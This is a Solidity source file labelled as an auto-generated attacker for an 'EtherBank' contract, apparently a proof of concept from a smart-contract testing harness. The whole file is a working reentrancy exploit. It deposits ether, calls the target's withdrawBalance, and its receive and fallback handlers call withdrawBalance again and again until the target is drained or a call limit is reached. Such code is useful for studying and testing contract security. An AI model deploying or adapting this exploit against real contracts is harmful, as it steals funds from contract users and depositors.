// SPDX-License-Identifier: MIT
// Auto-generated Attacker for EtherBank
// Pattern: standard
pragma solidity ^0.8.20;

interface IEtherBank {
    function addToBalance() external payable;
    function withdrawBalance() external;
    function getBalance(address) external view returns (uint256);
}

contract EtherBank_Attacker {
    IEtherBank public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IEtherBank(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.addToBalance{value: amount}();
    }

    function triggerAttack() external {
        target.withdrawBalance();
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.addToBalance{value: msg.value}();
        target.withdrawBalance();
    }

    /// @notice vm.store で残高セット済みの場合に withdrawBalance のみ実行
    function triggerAttack(uint256 _attackAmount) external {
        attackAmount = _attackAmount;
        attackCount = 0;
        target.withdrawBalance();
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance > 0 && attackCount < maxAttacks) {
            target.withdrawBalance();
        }
    }
}
